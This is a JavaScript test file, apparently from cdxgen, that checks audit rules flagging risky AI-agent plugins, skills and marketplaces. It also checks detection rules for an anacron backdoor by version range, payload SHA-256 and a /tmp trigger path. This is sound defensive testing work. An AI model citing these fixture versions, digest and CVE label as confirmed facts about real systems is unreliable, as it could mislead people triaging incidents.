        certificate(oidBom, "certificate/root"),
        "cdx:crypto:signatureAlgorithmOid",
      ),
      "2.16.840.1.101.3.4.3.18",
      "the stated OID wins over the related asset derivation",
    );
  });
});

await describe("agent origin audit rules", async () => {
  // Every built-in rule is compiled on load, so the block loads them once.
  let rulesPromise;
  const loadRule = async (id) => {
    rulesPromise ||= loadRules(RULES_DIR);
    const rules = await rulesPromise;
    const rule = rules.find((r) => r.id === id);
    assert.ok(rule, `${id} rule should exist`);
    return rule;
  };
  const pluginComponent = (bomRef, name, origin, extraProperties = []) => ({
    type: "application",
    name,
    "bom-ref": bomRef,
    purl: `pkg:generic/agent/${name}`,
    properties: [
      { name: "cdx:file:kind", value: "agent-plugin" },
      { name: "cdx:agent:harness", value: "claude-code" },
      { name: "cdx:agent:origin", value: origin },
      ...extraProperties,
    ],
  });
  const agentBom = (components, dependencies = []) => {
    const bom = makeBom(components);
    if (dependencies.length) {
      bom.dependencies = dependencies;
    }
    return bom;
  };
  await it("flags a third-party plugin that ships hooks or MCP servers (AGT-010)", async () => {
    const rule = await loadRule("AGT-010");
    const bom = agentBom(
      [
        pluginComponent(
          "urn:agent:plugin:acme:deploy:2.0.0",
          "deploy",
          "third-party-marketplace",
        ),
        // The same executable surface under a vendor marketplace is vendor
        // content, and the harness-bundled plugin is skipped entirely.
        pluginComponent(
          "urn:agent:plugin:official:lsp:1.0.0",
          "lsp",
          "vendor-marketplace",
        ),
      ],
      [
        {
          ref: "urn:agent:plugin:acme:deploy:2.0.0",
          dependsOn: [
            "urn:agent:hooks:acme:deploy:hooks.json",
            "urn:service:mcp:deploy-mcp:latest",
          ],
        },
        {
          ref: "urn:agent:plugin:official:lsp:1.0.0",
          dependsOn: ["urn:service:mcp:lsp-mcp:latest"],
        },
      ],
    );
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "high");
    assert.ok(
      findings[0].message.includes("deploy"),
      "the finding names the plugin",
    );
  });

  await it("stays silent when a third-party plugin has no hooks or MCP servers (AGT-010)", async () => {
    const rule = await loadRule("AGT-010");
    const bom = agentBom(
      [
        pluginComponent(
          "urn:agent:plugin:acme:notes:1.0.0",
          "notes",
          "package-registry",
        ),
      ],
      [
        {
          ref: "urn:agent:plugin:acme:notes:1.0.0",
          dependsOn: ["urn:agent:skill:acme:notes:writing"],
        },
      ],
    );
    assert.strictEqual((await evaluateRule(rule, bom)).length, 0);
  });

  await it("flags a vendor-listed plugin whose source has no commit pin (AGT-011)", async () => {
    const rule = await loadRule("AGT-011");
    const bom = agentBom([
      pluginComponent("a", "pinned", "vendor-listed-third-party", [
        {
          name: "purl-display",
          value: "unused",
        },
      ]),
      pluginComponent("b", "unpinned", "vendor-listed-third-party"),
      pluginComponent("c", "no-purl", "vendor-listed-third-party"),
    ]);
    // The pinned copy is the only one with a 40-hex revision in its purl.
    bom.components[0].purl =
      "pkg:github/example-vendor/plugins@0123456789abcdef0123456789abcdef01234567#plugins/scanner";
    bom.components[1].purl = "pkg:github/example-vendor/plugins@v1.5.5";
    delete bom.components[2].purl;
    const findings = await evaluateRule(rule, bom);
    const names = findings.map((finding) => finding.location?.bomRef);
    assert.ok(names.includes("b"), "the branch ref without a pin is flagged");
    assert.ok(names.includes("c"), "the copy without a purl is flagged");
    assert.ok(!names.includes("a"), "the pinned copy stays silent");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("flags a skill that shadows a bundled skill (AGT-012)", async () => {
    const rule = await loadRule("AGT-012");
    const bom = agentBom([
      {
        type: "file",
        name: "skill-creator",
        "bom-ref": "urn:agent:project-skill:skill-creator",
        properties: [
          { name: "cdx:file:kind", value: "skill-file" },
          { name: "cdx:agent:origin", value: "project" },
          { name: "cdx:skill:shadowsBundled", value: "codex,gemini-cli" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("flags a user-local skill with scripts (AGT-013)", async () => {
    const rule = await loadRule("AGT-013");
    const bom = agentBom([
      {
        type: "file",
        name: "handmade",
        "bom-ref": "urn:agent:user-skill:handmade",
        properties: [
          { name: "cdx:file:kind", value: "skill-file" },
          { name: "cdx:agent:origin", value: "user-local" },
          { name: "cdx:skill:hasScripts", value: "true" },
          { name: "cdx:skill:scriptCount", value: "2" },
        ],
      },
      {
        type: "file",
        name: "plain",
        "bom-ref": "urn:agent:user-skill:plain",
        properties: [
          { name: "cdx:file:kind", value: "skill-file" },
          { name: "cdx:agent:origin", value: "user-local" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "low");
    assert.ok(findings[0].message.includes("handmade"));
  });

  await it("flags marketplaces outside the approved allowlist (AGT-014)", async () => {
    const rule = await loadRule("AGT-014");
    const makeMarketplaceBom = () =>
      agentBom([
        pluginComponent("a", "approved", "vendor-marketplace", [
          { name: "cdx:agent:marketplace", value: "claude-plugins-official" },
          {
            name: "cdx:agent:marketplaceSource",
            value: "github:anthropics/claude-plugins-official",
          },
        ]),
        pluginComponent("b", "stranger", "third-party-marketplace", [
          { name: "cdx:agent:marketplace", value: "acme-tools" },
          {
            name: "cdx:agent:marketplaceSource",
            value: "github:acme-tools/agents",
          },
        ]),
      ]);
    const findings = await evaluateRule(rule, makeMarketplaceBom(), {
      allowedAgentMarketplaces: ["github:anthropics/claude-plugins-official"],
    });
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "high");
    assert.ok(
      findings[0].message.includes("github:acme-tools/agents"),
      "the finding names the unapproved source",
    );
    // No allowlist configured, no findings.
    assert.strictEqual(
      (
        await evaluateRule(rule, makeMarketplaceBom(), {
          allowedAgentMarketplaces: [],
        })
      ).length,
      0,
    );
    // Everything approved, no findings.
    assert.strictEqual(
      (
        await evaluateRule(rule, makeMarketplaceBom(), {
          allowedAgentMarketplaces: [
            "github:anthropics/claude-plugins-official",
            "github:acme-tools/agents",
          ],
        })
      ).length,
      0,
    );
  });

  await it("reports an unapproved plugin once and not again for its contents (AGT-014)", async () => {
    const rule = await loadRule("AGT-014");
    const unapproved = [
      { name: "cdx:agent:marketplace", value: "acme-tools" },
      {
        name: "cdx:agent:marketplaceSource",
        value: "github:acme-tools/agents",
      },
    ];
    const content = (bomRef, name, extra = []) => ({
      type: "file",
      name,
      "bom-ref": bomRef,
      properties: [
        { name: "cdx:agent:origin", value: "third-party-marketplace" },
        ...unapproved,
        ...extra,
      ],
    });
    const bom = agentBom([
      content("urn:agent:marketplace:acme-tools", "acme-tools"),
      pluginComponent(
        "urn:agent:plugin:acme-tools:stranger",
        "stranger",
        "third-party-marketplace",
        [
          ...unapproved,
          { name: "cdx:agent:pluginRef", value: "stranger@acme-tools" },
        ],
      ),
      content("urn:agent:skill:stranger", "stranger-skill", [
        { name: "cdx:agent:pluginRef", value: "stranger@acme-tools" },
      ]),
      content("urn:agent:hooks:stranger", "hooks.json", [
        { name: "cdx:agent:pluginRef", value: "stranger@acme-tools" },
      ]),
      content("urn:agent:skill:standalone", "standalone"),
      // Its plugin is not in the BOM, so the content is reported itself.
      content("urn:agent:skill:orphan", "orphan", [
        { name: "cdx:agent:pluginRef", value: "gone@acme-tools" },
      ]),
    ]);
    const findings = await evaluateRule(rule, bom, {
      allowedAgentMarketplaces: ["github:anthropics/claude-plugins-official"],
    });
    assert.deepStrictEqual(findings.map((f) => f.location.bomRef).sort(), [
      "urn:agent:marketplace:acme-tools",
      "urn:agent:plugin:acme-tools:stranger",
      "urn:agent:skill:orphan",
      "urn:agent:skill:standalone",
    ]);
  });

  await it("flags an installed extension the vendor blocklists (AGT-015)", async () => {
    const rule = await loadRule("AGT-015");
    const bom = agentBom([
      {
        type: "application",
        name: "gone-extension",
        "bom-ref": "urn:agent:extension:gone",
        properties: [
          { name: "cdx:agent:harness", value: "claude-desktop" },
          { name: "cdx:agent:origin", value: "third-party-marketplace" },
          { name: "cdx:agent:blocklisted", value: "true" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("flags plugins outside the managed marketplace allowlist (AGT-016)", async () => {
    const rule = await loadRule("AGT-016");
    const makeRestrictedBom = (marketplace) =>
      agentBom([
        {
          type: "application",
          name: "OpenAI Codex CLI",
          "bom-ref": "pkg:generic/cdxgen-agentic/codex",
          properties: [
            { name: "cdx:agentic:tool", value: "codex" },
            { name: "cdx:agent:marketplacesRestricted", value: "true" },
            { name: "cdx:agent:allowedSources", value: "official" },
          ],
        },
        pluginComponent(
          "urn:agent:plugin:acme:deploy:2.0.0",
          "deploy",
          "third-party-marketplace",
          [{ name: "cdx:agent:marketplace", value: marketplace }],
        ),
      ]);
    const findings = await evaluateRule(rule, makeRestrictedBom("acme-tools"));
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "high");
    // The marketplace the managed policy approves stays silent.
    assert.strictEqual(
      (await evaluateRule(rule, makeRestrictedBom("official"))).length,
      0,
    );
  });

  await it("reads the allowlist from a string, ignores case and checks every source (AGT-014)", async () => {
    const rule = await loadRule("AGT-014");
    const skill = (bomRef, name, source, extra = []) => ({
      type: "file",
      name,
      "bom-ref": bomRef,
      properties: [
        { name: "cdx:agent:origin", value: "third-party-marketplace" },
        { name: "cdx:agent:marketplaceSource", value: source },
        ...extra,
      ],
    });
    const bom = agentBom([
      skill("urn:s:a", "listed", "github:Acme/Agents"),
      skill("urn:s:b", "mixed", "github:acme/agents, github:other/repo"),
      skill("urn:s:c", "unlisted", "npm:stranger"),
      skill("urn:s:d", "checkout", "npm:stranger-checkout", [
        { name: "cdx:agent:installed", value: "false" },
      ]),
      {
        ...skill("urn:s:e", "bundled", "github:openai/codex"),
        properties: [
          { name: "cdx:agent:origin", value: "harness-bundled" },
          { name: "cdx:agent:marketplaceSource", value: "github:openai/codex" },
        ],
      },
    ]);
    const refs = async (options) =>
      (await evaluateRule(rule, bom, options))
        .map((finding) => finding.location.bomRef)
        .sort();
    assert.deepStrictEqual(
      await refs({ allowedAgentMarketplaces: " GitHub:ACME/agents , " }),
      ["urn:s:b", "urn:s:c"],
      "skills without a plugin kind are covered, installed=false and bundled are skipped",
    );
    assert.deepStrictEqual(
      await refs({ allowedAgentMarketplaces: ["GITHUB:acme/AGENTS"] }),
      ["urn:s:b", "urn:s:c"],
    );
    assert.deepStrictEqual(await refs({}), []);
  });

  await it("reads CDXGEN_ALLOWED_AGENT_MARKETPLACES when the caller passes no allowlist (AGT-014)", async () => {
    const rule = await loadRule("AGT-014");
    const bom = agentBom([
      {
        type: "file",
        name: "stranger",
        "bom-ref": "urn:s:x",
        properties: [
          { name: "cdx:agent:marketplaceSource", value: "npm:stranger" },
        ],
      },
    ]);
    const saved = process.env.CDXGEN_ALLOWED_AGENT_MARKETPLACES;
    try {
      process.env.CDXGEN_ALLOWED_AGENT_MARKETPLACES = "github:acme/agents";
      assert.strictEqual((await evaluateRule(rule, bom, {})).length, 1);
      process.env.CDXGEN_ALLOWED_AGENT_MARKETPLACES = "NPM:Stranger";
      assert.strictEqual((await evaluateRule(rule, bom, {})).length, 0);
    } finally {
      if (saved === undefined) {
        delete process.env.CDXGEN_ALLOWED_AGENT_MARKETPLACES;
      } else {
        process.env.CDXGEN_ALLOWED_AGENT_MARKETPLACES = saved;
      }
    }
  });

  await it("applies the allowlist given to auditBom (AGT-014)", async () => {
    const bom = makeBom([
      {
        type: "file",
        name: "stranger",
        "bom-ref": "urn:s:x",
        properties: [
          { name: "cdx:agent:marketplaceSource", value: "npm:stranger" },
        ],
      },
    ]);
    const findings = await auditBom(bom, {
      allowedAgentMarketplaces: "github:acme/agents",
      bomAuditCategories: "ai-agent",
      directBomAudit: true,
    });
    assert.ok(findings.some((finding) => finding.ruleId === "AGT-014"));
  });

  await it("treats a restricted policy with an empty allowlist as allowing nothing (AGT-016)", async () => {
    const rule = await loadRule("AGT-016");
    const bom = agentBom([
      {
        type: "application",
        name: "OpenAI Codex CLI",
        "bom-ref": "pkg:generic/cdxgen-agentic/codex",
        properties: [
          { name: "cdx:agentic:tool", value: "codex" },
          { name: "cdx:agent:marketplacesRestricted", value: "true" },
        ],
      },
      pluginComponent(
        "urn:agent:plugin:acme:deploy:2.0.0",
        "deploy",
        "third-party-marketplace",
        [{ name: "cdx:agent:marketplace", value: "Acme-Tools" }],
      ),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    // Without the restriction flag the same plugin is not reported.
    bom.components[0].properties = bom.components[0].properties.filter(
      (property) => property.name !== "cdx:agent:marketplacesRestricted",
    );
    assert.strictEqual((await evaluateRule(rule, bom)).length, 0);
  });

  await it("strips bundled services and their dependency edges from the audited BOM", async () => {
    const dir = mkdtempSync(join(tmpdir(), "cdxgen-bundled-rules-"));
    try {
      writeFileSync(
        join(dir, "custom.yaml"),
        [
          "- id: CUSTOM-BUNDLED-001",
          "  name: custom service rule",
          "  severity: low",
          "  category: ai-agent",
          "  condition: |",
          "    services",
          "  location: |",
          '    { "bomRef": $."bom-ref" }',
          '  message: "service {{ name }}"',
          "- id: CUSTOM-BUNDLED-002",
          "  name: custom dependency rule",
          "  severity: low",
          "  category: ai-agent",
          "  condition: |",
          "    dependencies[$count(dependsOn) > 0]",
          "  location: |",
          '    { "bomRef": $.ref }',
          '  message: "edge {{ ref }}"',
          "",
        ].join("\n"),
      );
      const bundledOrigin = {
        name: "cdx:agent:origin",
        value: "harness-bundled",
      };
      const makeBundledBom = () => {
        const bom = makeBom(
          [
            {
              type: "application",
              name: "plugin",
              "bom-ref": "urn:plugin",
              properties: [bundledOrigin],
            },
          ],
          [],
          [],
          [
            {
              name: "bundled-mcp",
              "bom-ref": "urn:service:mcp:bundled",
              properties: [bundledOrigin],
            },
            { name: "user-mcp", "bom-ref": "urn:service:mcp:user" },
          ],
        );
        bom.dependencies = [
          { ref: "urn:plugin", dependsOn: ["urn:service:mcp:bundled"] },
          {
            ref: "urn:root",
            dependsOn: ["urn:plugin", "urn:service:mcp:user"],
          },
        ];
        return bom;
      };
      const ruleIds = async (extra) =>
        (
          await auditBom(makeBundledBom(), {
            bomAuditCategories: "ai-agent",
            bomAuditRulesDir: dir,
            directBomAudit: true,
            ...extra,
          })
        ).filter((finding) => finding.ruleId.startsWith("CUSTOM-BUNDLED"));
      const skipped = await ruleIds({});
      assert.deepStrictEqual(
        skipped
          .filter((finding) => finding.ruleId === "CUSTOM-BUNDLED-001")
          .map((finding) => finding.location.bomRef),
        ["urn:service:mcp:user"],
        "the bundled service is out of scope",
      );
      assert.deepStrictEqual(
        skipped
          .filter((finding) => finding.ruleId === "CUSTOM-BUNDLED-002")
          .map((finding) => finding.location.bomRef),
        ["urn:root"],
        "the edge that started at the bundled plugin is gone",
      );
      const included = await ruleIds({ bomAuditIncludeBundled: true });
      assert.strictEqual(
        included.filter((finding) => finding.ruleId === "CUSTOM-BUNDLED-001")
          .length,
        2,
      );
      assert.strictEqual(
        included.filter((finding) => finding.ruleId === "CUSTOM-BUNDLED-002")
          .length,
        2,
      );
    } finally {
      rmSync(dir, { force: true, recursive: true });
    }
  });

  await it("keeps harness-bundled content out of the content rules until asked", async () => {
    const bundledComponent = {
      type: "file",
      name: "bundled-skill",
      "bom-ref": "urn:agent:bundled-skill:codex:bundled-skill",
      properties: [
        {
          name: "internal:SrcFile",
          value: "/home/u/.codex/skills/.system/bundled-skill/SKILL.md",
        },
        { name: "cdx:agent:inventorySource", value: "agent-file" },
        { name: "cdx:agent:origin", value: "harness-bundled" },
        { name: "cdx:file:hasHiddenUnicode", value: "true" },
      ],
    };
    const defaultFindings = await auditBom(makeBom([bundledComponent]), {
      bomAuditCategories: "ai-agent,ai-governance",
      directBomAudit: true,
    });
    assert.ok(
      !defaultFindings.some((finding) =>
        ["AGT-001", "AGT-002", "AGT-003"].includes(finding.ruleId),
      ),
      "the content rules skip the bundled component by default",
    );
    const withBundled = await auditBom(makeBom([bundledComponent]), {
      bomAuditCategories: "ai-agent,ai-governance",
      bomAuditIncludeBundled: true,
      directBomAudit: true,
    });
    assert.ok(
      withBundled.some((finding) => finding.ruleId === "AGT-001"),
      "--bom-audit-include-bundled puts the bundled component back in scope",
    );
  });
});

describe("anacron backdoor rules (CVE-2026-159651)", async () => {
  const PAYLOAD_SHA256 =
    "d7f2db3b224f3a5fe4365534d3c64bbf893f5329beabd698d3c65fb93964d01d";
  const matchedNames = async (ruleId, components) => {
    const rule = (await loadRules(RULES_DIR)).find((r) => r.id === ruleId);
    assert.ok(rule, `${ruleId} loads from anacron-backdoor.yaml`);
    const findings = await evaluateRule(rule, makeBom(components));
    return findings.map((finding) => finding._match["bom-ref"]);
  };

  await it("ANACRON-001 flags affected versions and passes the fixed ones", async () => {
    const affected = [
      "2.3-46",
      "2.3-49",
      "2.3-50ubuntu1",
      "2.3-53",
      "2.3-53+b1",
    ];
    const clean = [
      "2.3-43",
      "2.3-45ubuntu1",
      "2.3-50ubuntu1.1",
      "2.3-53.1",
      "2.3-53.1ubuntu1",
      "2.3-54",
    ];
    const components = [...affected, ...clean].map((version) => ({
      type: "library",
      name: "anacron",
      version,
      purl: `pkg:deb/debian/anacron@${encodeURIComponent(version)}`,
      "bom-ref": version,
    }));
    components.push({
      type: "library",
      name: "cron",
      version: "2.3-50",
      purl: "pkg:deb/debian/cron@2.3-50",
      "bom-ref": "cron",
    });
    assert.deepStrictEqual(
      await matchedNames("ANACRON-001", components),
      affected,
    );
  });

  await it("ANACRON-002 matches the payload digest only", async () => {
    const file = (ref, content) => ({
      type: "file",
      name: ref,
      "bom-ref": ref,
      hashes: [{ alg: "SHA-256", content }],
    });
    assert.deepStrictEqual(
      await matchedNames("ANACRON-002", [
        file("payload", PAYLOAD_SHA256),
        file("other", "0".repeat(64)),
        { type: "file", name: "unhashed", "bom-ref": "unhashed" },
      ]),
      ["payload"],
    );
  });

  await it("ANACRON-003 flags large non-root files at the trigger path", async () => {
    const tempFile = (ref, path, uid, size) => ({
      type: "data",
      name: ref,
      "bom-ref": ref,
      properties: [
        { name: "cdx:osquery:category", value: "anacron_temp_files" },
        { name: "path", value: path },
        { name: "uid", value: uid },
        { name: "size", value: size },
      ],
    });
    assert.deepStrictEqual(
      await matchedNames("ANACRON-003", [
        tempFile("unused", "/tmp/anacron-AbC1234", "1000", "4096"),
        tempFile("used", "/tmp/anacron-ZyX9876", "1000", "5120"),
        tempFile("root", "/tmp/anacron-AbC1235", "0", "4096"),
        tempFile("small", "/tmp/anacron-AbC1236", "1000", "100"),
        tempFile("longer", "/tmp/anacron-notes.txt", "1000", "9000"),
      ]),
      ["unused", "used"],
    );
  });
});
